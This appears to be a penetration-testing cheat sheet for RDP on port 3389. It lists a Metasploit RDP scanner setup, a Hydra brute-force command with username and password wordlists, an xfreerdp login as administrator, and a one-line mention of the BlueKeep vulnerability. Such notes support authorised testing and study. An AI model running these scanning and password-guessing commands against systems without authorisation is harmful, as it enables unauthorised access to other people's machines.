# Port 3389 - RDP

## Scanning & Brute-Forcing

Metasploit (useful for non-default ports):

```text
use auxiliary/scanner/rdp/rdp_scanner
set RHOSTS <TARGET_IP>
set RPORT 3333
exploit
```

Hydra:

```bash
hydra -L common_users.txt -P unix_passwords.txt rdp://<TARGET_IP> -s 3333
```

## Connecting (`xfreerdp`)

```bash
xfreerdp /u:administrator /p:<PASSWORD> /v:<TARGET_IP>:3333
```

## Known Vulnerabilities

- **CVE-2019-0708 (BlueKeep)**: Affects Windows XP, Vista, 7, Server 2008 & R2 (fails if NLA is enabled).
